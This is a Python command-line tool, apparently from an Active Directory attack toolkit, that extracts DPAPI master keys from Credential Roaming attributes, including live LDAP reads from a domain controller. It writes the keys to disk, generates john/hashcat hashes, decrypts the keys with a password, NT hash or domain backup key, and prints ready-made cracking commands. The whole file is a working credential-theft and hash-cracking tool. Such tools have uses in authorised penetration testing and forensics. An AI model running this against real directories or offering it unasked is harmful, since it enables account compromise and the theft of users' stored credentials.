#!/usr/bin/env python3
"""Extract and decrypt DPAPI master keys from Credential Roaming data.

The input can be the LDIF file written by read_credentials_attribute.py, a
single roaming token (file or hexadecimal), or an existing master key file.
Every master key is written to disk, a john/hashcat compatible hash is
generated, and when a password, NT hash, user SHA1 or domain backup key is
given the master key is decrypted as well.
"""

from __future__ import annotations

import argparse
import os
import sys

# Allow running this file directly from the helpers directory.
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))

from impacket.dpapi import MasterKeyFile

from helpers.dpapi_tools import (
    build_dpapimk_hashes,
    decrypt_masterkey,
    parse_cng_transport,
)
from helpers.roaming import (
    ATTRIBUTE_ACCOUNT_CREDENTIALS,
    ATTRIBUTE_MASTER_KEYS,
    is_roaming_token,
    parse_roaming_token,
    read_ldif_attributes,
    sid_to_string,
    tokens_from_values,
)

MASTER_KEY_ATTRIBUTES = (
    ATTRIBUTE_MASTER_KEYS.lower(),
    ATTRIBUTE_ACCOUNT_CREDENTIALS.lower(),
)


def _clean_hex(value: str) -> str:
    value = "".join(value.split())
    if value.lower().startswith("0x"):
        value = value[2:]
    return value


def _entries_from_token_blobs(
    blobs: list[tuple[bytes, str]]
) -> list[dict]:
    """Return master key entries from (token blob, source) pairs."""
    entries = []
    seen_guids = set()

    for blob, source in blobs:
        try:
            token = parse_roaming_token(blob)
        except ValueError:
            continue

        if token.token_type == 0:
            if token.identifier in seen_guids:
                continue
            seen_guids.add(token.identifier)
            entries.append(
                {
                    "guid": token.identifier,
                    "data": token.data,
                    "source": source,
                }
            )
        elif token.token_type == 9:
            transport = parse_cng_transport(token.data)
            if not transport:
                continue
            for master_key in transport["embedded_masterkeys"]:
                if master_key["guid"] in seen_guids:
                    continue
                seen_guids.add(master_key["guid"])
                entries.append(
                    {
                        "guid": master_key["guid"],
                        "data": master_key["data"],
                        "source": f"{source} (embedded in %9)",
                    }
                )

    return entries


def _read_live(args: argparse.Namespace):
    """Read the attributes from a live domain controller."""
    import asyncio
    from types import SimpleNamespace

    from helpers.ad_client import fetch_roaming_attributes, prepare_config

    if not args.input:
        raise ValueError(
            "--live needs an account name or distinguished name as the input"
        )
    if not args.bind_user:
        raise ValueError("--live needs --bind-user")
    if not args.bind_domain:
        raise ValueError("--live needs --bind-domain")

    connection = SimpleNamespace(
        domain=args.bind_domain,
        username=args.bind_user,
        password=args.bind_password or "",
        nthash=args.bind_hash or "",
        kerberos=False,
        ntlm=args.ntlm,
        ccache=args.ccache,
        kirbi=None,
        keytab=None,
        pfx=None,
        pfx_password=None,
        aes_key=args.bind_aes_key,
        rc4_key=args.bind_rc4_key,
        no_tgt=args.no_tgt,
        tgt_output=args.tgt_output,
        host=args.dc_host,
        dc_ip=args.dc_ip,
        gc=args.gc,
        ldaps=args.ldaps,
        dns=args.dns,
        timeout=args.timeout,
    )

    config = prepare_config(connection)
    result = asyncio.run(
        fetch_roaming_attributes(
            config, args.input, distinguished_name=args.dn
        )
    )

    sid = args.sid or result["sid"]
    username = args.username or result["sam_account_name"]
    source = f"live LDAP ({args.input})"
    blobs = [
        (blob, source)
        for blob in result["master_keys"] + result["account_credentials"]
    ]
    return _entries_from_token_blobs(blobs), sid, username, source


def _read_input(args: argparse.Namespace):
    """Return (entries, sid, username, source description).

    entries is a list of dictionaries with guid, data and source keys.
    """
    if args.live:
        return _read_live(args)

    entries = []
    sid = args.sid or ""
    username = args.username or ""

    if args.hex:
        blob = bytes.fromhex(_clean_hex(args.hex))
        if is_roaming_token(blob):
            token = parse_roaming_token(blob)
            if token.token_type != 0:
                raise ValueError(
                    f"The token is a %{token.token_type} token, not a master key"
                )
            entries.append(
                {
                    "guid": token.identifier,
                    "data": token.data,
                    "source": "hexadecimal token",
                }
            )
        else:
            guid = args.guid or "masterkey"
            entries.append(
                {"guid": guid, "data": blob, "source": "hexadecimal data"}
            )
        return entries, sid, username, "hexadecimal input"

    if not args.input:
        raise ValueError("Provide an LDIF file, a token file or --hex")

    if not os.path.exists(args.input):
        raise ValueError(f"{args.input} does not exist")

    with open(args.input, "rb") as input_file:
        data = input_file.read()

    if is_roaming_token(data):
        token = parse_roaming_token(data)
        if token.token_type != 0:
            raise ValueError(
                f"The token is a %{token.token_type} token, not a master key"
            )
        entries.append(
            {"guid": token.identifier, "data": token.data, "source": args.input}
        )
        return entries, sid, username, args.input

    # Master key files start with a version dword and contain a UTF-16 GUID.
    try:
        header = MasterKeyFile(data)
        master_key_length = header["MasterKeyLen"]
        if (
            master_key_length > 0
            and len(data) >= len(header) + master_key_length
        ):
            guid = header["Guid"].decode("utf-16le", errors="replace").strip(
                "\x00"
            )
            if guid:
                entries.append(
                    {"guid": guid, "data": data, "source": args.input}
                )
                return entries, sid, username, args.input
    except Exception:
        pass

    raw_attributes = read_ldif_attributes(args.input)

    if not sid:
        raw_sid = (raw_attributes.get("objectsid") or [b""])[0]
        if raw_sid:
            sid = sid_to_string(raw_sid)
    if not username:
        raw_name = (raw_attributes.get("samaccountname") or [b""])[0]
        if raw_name:
            username = raw_name.decode("utf-8", errors="replace")

    blobs = []
    for attribute in MASTER_KEY_ATTRIBUTES:
        for blob in tokens_from_values(raw_attributes.get(attribute, [])):
            blobs.append((blob, f"{args.input} ({attribute})"))
    entries.extend(_entries_from_token_blobs(blobs))

    return entries, sid, username, args.input


def extract(args: argparse.Namespace) -> int:
    entries, sid, username, source = _read_input(args)
    if not entries:
        print(f"Error: no master key found in {source}", file=sys.stderr)
        return 1

    os.makedirs(args.output_dir, exist_ok=True)
    print(f"[*] Source: {source}")
    print(f"[*] Account: {username or '<unknown>'}  SID: {sid or '<unknown>'}")

    if not sid:
        print(
            "[!] No SID available. Use --sid so john and the decryption "
            "functions can derive the right key."
        )

    decryption_requested = bool(
        args.password
        or args.nthash
        or args.user_sha1
        or args.domain_backup_key
    )

    for entry in entries:
        guid = entry["guid"].strip("{}").lower()
        master_key_path = os.path.join(args.output_dir, guid)
        with open(master_key_path, "wb") as master_key_file:
            master_key_file.write(entry["data"])
        print(f"\n[+] {guid}  ({len(entry['data'])} bytes)")
        print(f"    source : {entry['source']}")
        print(f"    file   : {master_key_path}")

        if sid:
            hash_lines = build_dpapimk_hashes(entry["data"], sid, username)
            hash_path = os.path.join(args.output_dir, f"{guid}.hash")
            with open(hash_path, "w", encoding="utf-8") as hash_file:
                hash_file.write("\n".join(hash_lines) + "\n")
            print(f"    hashes : {hash_path}")
            for hash_line in hash_lines:
                print(f"      {hash_line}")
            print("    crack  :")
            print(
                "      john --format=DPAPImk "
                f"--wordlist=/usr/share/wordlists/rockyou.txt {hash_path}"
            )
            print(
                "      hashcat -m 15300 "
                f"{hash_path} /usr/share/wordlists/rockyou.txt"
            )
        else:
            print("    hashes : skipped (--sid is required)")

        if decryption_requested:
            if not sid:
                print("    decrypt: skipped (--sid is required)")
                continue
            master_key = decrypt_masterkey(
                entry["data"],
                sid,
                password=args.password,
                nthash=args.nthash,
                user_sha1=args.user_sha1,
                domain_backup_key_path=args.domain_backup_key,
            )
            if not master_key:
                print(
                    "    decrypt: failed with the supplied credential "
                    "(wrong password, hash or backup key)"
                )
                continue
            hexadecimal_path = os.path.join(
                args.output_dir, f"{guid}.masterkey.hex"
            )
            binary_path = os.path.join(args.output_dir, f"{guid}.masterkey")
            with open(hexadecimal_path, "w", encoding="utf-8") as hex_file:
                hex_file.write(master_key.hex() + "\n")
            with open(binary_path, "wb") as binary_file:
                binary_file.write(master_key)
            print(f"    decrypt: OK  {master_key.hex()}")
            print(f"    binary : {binary_path}")
            print(f"    hex    : {hexadecimal_path}")
            print("    next   :")
            print(
                "      read_account_credentials.py <ldif> "
                f"--masterkey {master_key.hex()} --sid {sid}"
            )

    return 0


def main() -> int:
    parser = argparse.ArgumentParser(
        description=(
            "Extract DPAPI master keys from Credential Roaming data and "
            "generate john/hashcat hashes"
        )
    )
    parser.add_argument(
        "input",
        nargs="?",
        help="LDIF file, roaming token file, master key file or live account",
    )
    parser.add_argument(
        "--hex",
        help="Roaming token or master key given as a hexadecimal string",
    )
    parser.add_argument(
        "--guid",
        help="GUID to use when --hex contains a bare master key",
    )
    parser.add_argument(
        "--output-dir",
        default="masterkeys",
        help="Directory for the extracted files (default masterkeys)",
    )
    parser.add_argument("--sid", help="SID of the account that owns the keys")
    parser.add_argument("--username", help="Account name used in john hashes")

    live = parser.add_argument_group("live directory")
    live.add_argument(
        "--live",
        action="store_true",
        help="Read the attributes from a live domain controller",
    )
    live.add_argument("--bind-domain", help="Domain of the bind account")
    live.add_argument("--bind-user", help="Bind account name")
    live.add_argument(
        "--dn",
        action="store_true",
        help="Treat the input as a distinguished name",
    )
    live.add_argument("--bind-password", help="Password of the bind account")
    live.add_argument("--bind-hash", help="NT hash of the bind account")
    live.add_argument(
        "--bind-aes-key", help="Kerberos AES key of the bind account"
    )
    live.add_argument(
        "--bind-rc4-key", help="Kerberos RC4 key of the bind account"
    )
    live.add_argument("--dc-host", help="Domain controller host name")
    live.add_argument("--dc-ip", help="Domain controller IP address")
    live.add_argument("--ccache", help="Kerberos ccache of the bind account")
    live.add_argument(
        "--ntlm",
        action="store_true",
        help="Force NTLM for the bind instead of Kerberos",
    )
    live.add_argument(
        "--no-tgt",
        action="store_true",
        help="Let badldap authenticate without a separate TGT",
    )
    live.add_argument("--tgt-output", help="Where to save the requested TGT")
    live.add_argument(
        "--ldaps", action="store_true", help="Use LDAP over TLS"
    )
    live.add_argument(
        "--gc", action="store_true", help="Use the Global Catalog port"
    )
    live.add_argument("--dns", help="DNS server used for AD name resolution")
    live.add_argument(
        "--timeout",
        type=int,
        default=0,
        help="LDAP connection timeout in seconds",
    )

    decryption = parser.add_argument_group("decryption")
    decryption.add_argument("--password", help="Windows password of the account")
    decryption.add_argument("--nthash", help="NT hash of the account")
    decryption.add_argument(
        "--user-sha1",
        help="SHA1 of the user's password, as found in DPAPI_SYSTEM",
    )
    decryption.add_argument(
        "--domain-backup-key",
        help="Domain backup key in .pvk or private key format",
    )

    args = parser.parse_args()

    try:
        return extract(args)
    except Exception as error:  # noqa: BLE001 - command line tool
        print(f"Error: {error}", file=sys.stderr)
        return 1


if __name__ == "__main__":
    sys.exit(main())
